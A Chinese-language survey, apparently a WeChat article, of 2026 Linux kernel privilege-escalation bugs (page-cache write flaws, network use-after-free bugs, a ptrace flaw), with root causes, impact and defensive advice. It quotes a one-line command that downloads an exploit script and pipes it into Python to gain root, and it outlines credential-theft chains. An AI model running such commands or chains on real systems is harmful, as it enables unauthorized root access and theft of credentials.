# 2026 年 Linux 内核 LPE 技术综述:page-cache 写原语家族 + 网络子系统 UAF

> **导读**:2026 年是 Linux 本地提权(LPE)的"大年"——自 Dirty COW(2016)延续至今的"污染只读文件缓存(page-cache)改写 SUID 二进制"技术路线集中爆发:Copy Fail、Dirty Frag、Fragnesia、DirtyClone、pedit COW,一路打到 XFS 文件系统分配层的 RefluXFS;另一条线是网络子系统 UAF(tc_action、nftables 等)借 userns 入口批量复现,还有 ptrace 逻辑缺陷。本文按漏洞类别逐一拆解,给出统一防御建议;完整 PoC 见文末附录。

---

## 一、2026 年 LPE CVE 全景表

| CVE | 名称 | 类别 | 攻击入口 | 关键影响 |
|---|---|---|---|---|
| CVE-2026-31431 | **Copy Fail** | AF_ALG 逻辑缺陷 | 本地非特权用户 | page-cache 写 → 污染 SUID → root;容器逃逸 |
| CVE-2026-43284 + 43500 | **Dirty Frag** | xfrm-ESP / RxRPC | userns(或 rxrpc 模块) | 双原语链 page-cache 写 → root |
| CVE-2026-46300 | **Fragnesia** | Dirty Frag 变种 | 网络路径 | page-cache 写 → root |
| CVE-2026-43503 | **DirtyClone** | skb clone flag 传播失败 | 网络路径 | page-cache 污染 → root |
| CVE-2026-46331 | **pedit COW** | act_pedit 部分 COW 失败 | userns + CAP_NET_ADMIN | page-cache 越界写 → 污染 SUID |
| CVE-2026-64600 | **RefluXFS** | XFS reflink COW 竞态 | 本地非特权用户 | **块层覆盖任意可读文件**,持久化、无日志 |
| CVE-2026-46333 | **ptrace** | `__ptrace_may_access()` 逻辑缺陷 | 本地非特权用户 | 凭据泄露 / root 命令执行 |
| CVE-2026-53264 | **tc_action UAF** | net/sched 竞态 UAF | userns + CAP_NET_ADMIN | UAF → root |
| CVE-2026-43456 | **bonding 类型混淆** | 网络子系统 | userns | 类型混淆 |
| CVE-2026-23111 | **nftables UAF** | netfilter | userns + CAP_NET_ADMIN | UAF → root |
| 其他 | PinTheft、46215(DRM)、Bad Epoll、Januscape(KVM)、OVSwrap | 分散 | 分散 | 影响分散 |

---

## 二、主题一:page-cache 写原语家族(Dirty 家族)

### 2.1 一条延续十年的技术主线

Dirty COW(2016,CVE-2016-5195)开创了"**写只读文件缓存**"这一 LPE 思路:让内核把攻击者数据写入**只读文件(如 SUID 二进制、/etc/passwd)在 page-cache 中的页**。此后这个原语被反复重演,2026 年迎来集中爆发——不同子系统里,都出现了"内核误把只读/共享页当作可写私有页"的逻辑缺陷。**共同点:都针对 page-cache,都指向 SUID 二进制,都不需要竞态(Dirty COW 需要竞态,2026 这批大多是确定性逻辑缺陷)。**

### 2.2 Copy Fail(CVE-2026-31431)——最"干净"的一击

- **根因**:`AF_ALG`(内核加密 API 的用户态接口)中 `authencesn` 路径的一个 **2017 年引入的原地优化**有逻辑缺陷:page-cache 页被错误放入**可写的目标散列列表(scatterlist)**。`splice()` 把数据从 AF_ALG 套接字送进 page-cache,实现**可控的 4 字节写**。
- **特点**:"straight-line logic flaw",**无竞态、无内核偏移依赖、100% 可靠**——官方 PoC 仅 **732 字节 Python 脚本**,`curl https://copy.fail/exp | python3 && su` 即可在任何主流发行版上拿 root。
- **入口**:仅需本地非特权账户;`AF_ALG` 在几乎所有发行版默认开启。
- **影响面**:2017 年至补丁前的所有内核;Ubuntu/AL2023/RHEL10/SUSE16 均实测 root;**容器逃逸风险高**(page-cache 在宿主机层共享,Kubernetes/CI/多租户环境跨租户)。
- **修复**:主线上回退 2017 年的原地优化(commit `a664bf3d603d`);缓解为禁用 `algif_aead` 模块或 seccomp 阻断 AF_ALG。
- **发现**:Xint Code(Theori),扫描 Linux crypto/ 子系统约一小时发现。

### 2.3 Dirty Frag(CVE-2026-43284 + 43500)——两个原语互补

- **命名**:攻击"弄脏"(dirty)`struct sk_buff` 的 `frag` 成员。
- **双原语**:
  - **xfrm-ESP(CVE-2026-43284)**:提供"类 Copy Fail 的强大 4 字节 STORE 原语",但**需要创建用户命名空间的权限**;即使 Copy Fail 已缓解(`algif_aead` 黑名单),仍然有效;
  - **RxRPC(CVE-2026-43500)**:**不需要 userns 权限**,但 `rxrpc.ko` 大多发行版默认不加载(Ubuntu 默认加载)。两者互补,若 Ubuntu 用 AppArmor 阻断 unpriv userns,就走 RxRPC。
- **确定性逻辑 bug,无竞态**,内核崩溃风险低、成功率高。影响内核跨度约 9 年(2017/2023 起)。Ubuntu/RHEL/openSUSE/CentOS/Alma/Fedora 均实测。
- **修复**:两个 CVE 均已上游修复;缓解为禁用 `esp4/esp6/rxrpc` 模块 + `echo 3 > /proc/sys/vm/drop_caches` 清污染缓存。

### 2.4 Fragnesia(CVE-2026-46300)

- Dirty Frag 家族变种(ESP-in-TCP 等路径),同属 page-cache 写。与 Dirty Frag 同一类别,**模块级缓解(禁用对应模块)有效**。

### 2.5 DirtyClone(CVE-2026-43503)

- `skb clone / frag` 相关的 **flag 传播失败**导致 page-cache 污染。JFrog 发布 walkthrough + PoC。Dirty Frag 后续变种。

### 2.6 pedit COW(CVE-2026-46331)

- **net/sched `act_pedit` 部分 COW 失败** → page-cache 越界写,污染 `/bin/su` 等 SUID 二进制。
- **入口**:unprivileged userns 获取 `CAP_NET_ADMIN`(和 OVSwrap/tc_action 同款入口)。影响 RHEL/Debian/Ubuntu 等。sgkdev 发布官方公开 PoC。

### 2.7 RefluXFS(CVE-2026-64600)——这次不在内存里,在文件系统分配层

这是 2026 年家族里**最重的一击**,因为它绕过了几乎所有常见防御:

- **根因**:XFS **reflink + 写时复制(CoW)** 路径的**竞态**。两个并发的 `O_DIRECT` 写指向同一 reflink 文件时,内核为避免死锁在等事务日志空间时**放弃 inode 锁**;在窗口期内第二个写者完成 CoW 周期、把原块引用计数降为 1;第一个写者重新拿到锁后,用**过期物理块地址**看到计数 1,误判"块已私有",直接写入**原文件的物理块**。
- **为什么 O_DIRECT 关键**:绕过 page-cache、无重校验,写入直接落盘 → **修改持久化、重启后仍在**。
- **无内核日志**:操作发生在文件系统分配层,绕过标准元数据检查,传统监控看不见。
- **防御无效性**:KASLR/SMEP/SMAP(针对内存攻击面)、kernel lockdown、SELinux(实测不阻断)、seccomp、容器隔离、live-patching **统统不适用**——漏洞在"内存/系统调用/权限边界"之下的文件系统层工作。
- **影响**:内核 v4.11(2017)起的全部,影响默认 XFS + reflink 的 **RHEL/CentOS/Oracle/Rocky/Alma/Amazon/Fedora**,Qualys 估计**全球超 1640 万台**。
- **修复**:仅能打补丁 + **完整重启**;Qualys 定性为**紧急优先级**,称"没有可靠或实用的临时缓解"。发现过程中与 Anthropic 的结构化研究合作(Claude 辅助审计 + 人工验证)。

---

## 三、主题二:网络子系统的 UAF 与竞态(userns + CAP_NET_ADMIN 入口)

2026 年另一条密集的线:网络子系统的内存破坏,借"**unprivileged userns → CAP_NET_ADMIN**"这个标准入口批量出现——它已成为 Linux 内核 LPE 的"默认登录方式"(和 2025 年起多个 userns 提权一脉相承)。

- **CVE-2026-53264(net/sched `tc_action` 竞态 UAF)**:STAR Labs 发现,**AI 辅助审计**的产物,可转 root(需 userns 等条件),对 CentOS Stream 等测试成功,公开 exploit writeup + 代码。
- **CVE-2026-43456(bonding 类型混淆)**:网络子系统类型混淆,userns 入口。
- **CVE-2026-23111(nftables UAF)**:netfilter 的 UAF,标准 userns + CAP_NET_ADMIN 入口。
- **OVSwrap(CVE-2026-64531)**:本系列已单独分析过的 OVS 内核 LPE——16 位 `nla_len` 回绕,同样经 userns 入口,无需初始命名空间权限。(详见本公众号《OVSwrap》专文。)

**这类漏洞的共同画像**:入口统一(userns 里 `CAP_NET_ADMIN`)、目标统一(netfilter/tc/OVS 等网络对象)、根因统一(UAF/类型混淆/逻辑缺陷)。**只要 userns 未被禁用,普通用户就在与整个网络子系统攻击面对抗。**

---

## 四、主题三:访问控制逻辑缺陷

### CVE-2026-46333(ptrace 路径提权)

- **根因**:`__ptrace_may_access()` 在目标进程执行 `do_exit()`、`mm` 已置 NULL 时,会**跳过 dumpable 检查分支,但仍继续调用 `security_ptrace_access_check()`**——正在丢弃凭证的特权进程仍可被 ptrace 触达。
- **组合**:漏洞 + **`pidfd_getfd()`**(v5.6 起)——攻击者可**捕获正在退出的特权进程已打开的文件描述符与已认证的 IPC 通道,在自己的 uid 下复用**。
- **四种利用**:
  1. **chage**(setuid-root)→ 读 `/etc/shadow`(凭据泄露);
  2. **ssh-keysign**(setuid-root)→ 泄露 SSH 主机私钥;
  3. **pkexec** → 劫持认证上下文执行任意 root 命令;
  4. **accounts-daemon** → 劫持到 systemd 的已认证 dbus 连接执行 root 命令。
- **影响**:内核自 v4.10-rc1(2016)起;Debian/Ubuntu/Fedora/RHEL/SUSE 等。
- **缓解**:`kernel.yama.ptrace_scope = 2`(要求 `CAP_SYS_PTRACE`,阻断非特权 `pidfd_getfd`),不可逆、需评估对调试/容器的影响;根治靠打补丁。

---

## 五、其他值得关注

- **PinTheft(RDS + io_uring)**:RDS 协议 + io_uring 的组合,主要在 Arch 默认内核上验证。
- **CVE-2026-46215(DRM GEM UAF)**:图形子系统 GEM 对象 UAF。
- **Bad Epoll**:epoll 相关利用。
- **Januscape(KVM)**:KVM 虚拟化路径。
- 综合跟踪器(Wisconsin 2026 Linux LPE 跟踪表)与 `lpe-toolkit`、`page-cache-corruption-lpes` 等工具包持续收录中。

---

## 六、共同主题技术分析

**1. "page-cache 写"是 2026 年 LPE 的最大主题,而且越来越难防**
Dirty COW 后十年,写原语从"内存竞态"(Dirty COW)进化到"确定性逻辑缺陷"(Copy Fail、Dirty Frag、Fragnesia、DirtyClone、pedit COW),甚至"文件系统分配层竞态"(RefluXFS)。**共同后果是污染只读文件缓存、改写 SUID 二进制**。这类攻击的可怕之处在于:它发生在"内存防御(KASLR/SMEP/SMAP)、权限边界、seccomp"通常不覆盖的层面。

**2. RefluXFS 是防御失效的极端样本**
当漏洞位于文件系统分配层时,**SELinux Enforcing、kernel lockdown、KASLR、容器隔离全部无效**,修改持久化且无日志。它提醒:**"分层防御"的前提是各层覆盖同一攻击面**,而文件系统/块层的攻击面,恰恰是大多数加固清单的盲区。这类漏洞只能"打补丁 + 重启",没有临时缓解——对 1640 万台系统的运维者,这是最棘手的一类。

**3. userns + CAP_NET_ADMIN 已成为标准提权入口**
网络子系统的一批 UAF/类型混淆/逻辑缺陷(OVSwrap、tc_action、nftables、bonding、pedit COW)都走"unprivileged userns → CAP_NET_ADMIN"。**禁用 unprivileged userns** 是最有效的单一缓解——它不能挡一切,但能挡住"网络子系统家族"的大部分入口。

**4. "AI 辅助挖掘"进入内核漏洞主赛道**
RefluXFS 的发现与 Anthropic 结构化研究合作有关,tc_action(CVE-2026-53264)明确是 AI 辅助审计的产物,OVSwrap 是 LLM 几何图解辅助挖掘。**2026 年是"AI 挖内核漏洞"从实验室走向实绩的一年**——这既意味着漏洞发现的加速,也意味着未打补丁系统被武器化的时间窗口在缩短。

**5. 已修复 ≠ 已安全:发布节奏 vs 运维节奏**
Copy Fail、Dirty Frag、RefluXFS 等都已上游修复,但**企业发行版的 backport 与用户的"打补丁 + 重启"周期**远慢于 PoC 传播(部分已进 CISA KEV、Metasploit)。现实是:公开 PoC 出现后,未打补丁的机器在技术上等于裸奔。**补丁管理,尤其是"必须重启"的内核补丁,是这类漏洞唯一的解药。**

---

## 七、统一防御建议

1. **立即打内核补丁并重启**(尤其 RefluXFS 涉及的 XFS 发行版,补丁后**必须完整重启**才生效);
2. **禁用 unprivileged 用户命名空间**(`kernel.unprivileged_userns_clone=0` 或 AppArmor 限制)——挡住网络子系统家族大部分入口(注意:Copy Fail/RefluXFS 不需要 userns,别只依赖这一条);
3. **按模块收紧**:禁用不需要的 `algif_aead`、`esp4/esp6`、`rxrpc` 等模块,并 `echo 3 > /proc/sys/vm/drop_caches` 清污染缓存(缓解 Dirty 家族);
4. **提升 ptrace 门槛**:`kernel.yama.ptrace_scope=2`(评估对调试/容器的影响);
5. **seccomp/沙箱**:对不可信工作负载(容器/CI/沙箱)阻断 AF_ALG 等危险套接字;
6. **监控**:关注 SUID 二进制被修改的痕迹(RefluXFS 无日志,需靠基线/完整性检测)、异常内核模块加载;
7. **多租户环境**:Kubernetes/CI/云沙箱默认按"可逃逸"设计隔离,及时跟踪 CISA KEV 与 LPE 跟踪器。

---

## 附录:PoC 获取方式

本文为完整技术分析。文中各漏洞的**公开 PoC 与完整链接索引已整理进配套仓库**:按 CVE 组织,含 Copy Fail / Dirty Frag / pedit COW(官方 PoC)与 DirtyClone / Fragnesia / ptrace(社区 PoC)。

**获取方式**:关注本公众号,在后台回复关键词 **LINUX-LPE-2026**(或 **linux-lpe-2026**),即可获取完整 PoC 收录仓库的链接。

> ⚠️ 各 PoC 仅供安全研究、漏洞验证与防御性测试使用;社区 PoC 未经真机验证,请在可销毁环境运行,勿对未授权系统使用。

## 参考与跟踪

- copy.fail(Copy Fail 官方披露):https://copy.fail/
- Tevora Copy Fail 分析:https://www.tevora.com/threat-blog/local-privilege-escalation-in-the-linux-kernel/
- VulnCheck 系列(2026 Linux LPE):https://www.vulncheck.com/blog/copy-fails-descendants-recent-linux-lpes
- Qualys RefluXFS(CVE-2026-64600):https://blog.qualys.com/vulnerabilities-threat-research/2026/07/22/refluxfs-a-linux-kernel-local-privilege-escalation-to-root-in-xfs-cve-2026-64600
- oss-security RefluXFS 披露:https://seclists.org/oss-sec/2026/q3/214
- Qualys ptrace(CVE-2026-46333):https://blog.qualys.com/vulnerabilities-threat-research/2026/05/20/cve-2026-46333-local-root-privilege-escalation-and-credential-disclosure-in-the-linux-kernel-ptrace-path
- Wisconsin 2026 Linux LPE 跟踪表:https://kb.wisc.edu/tcd/161417
- 各漏洞分析:V4bel(writeup)、Wiz / Infosecurity(Fragnesia)、JFrog(DirtyClone)、Hoplon / Cyberpress(pedit COW)、STAR Labs / The Hacker News(tc_action)

> **免责声明**:本文技术细节来自上述公开研究资料与官方披露;文中"个人分析"为作者观点,非官方定性。各漏洞 PoC 的获取方式见文末附录,请以官方公告为准。
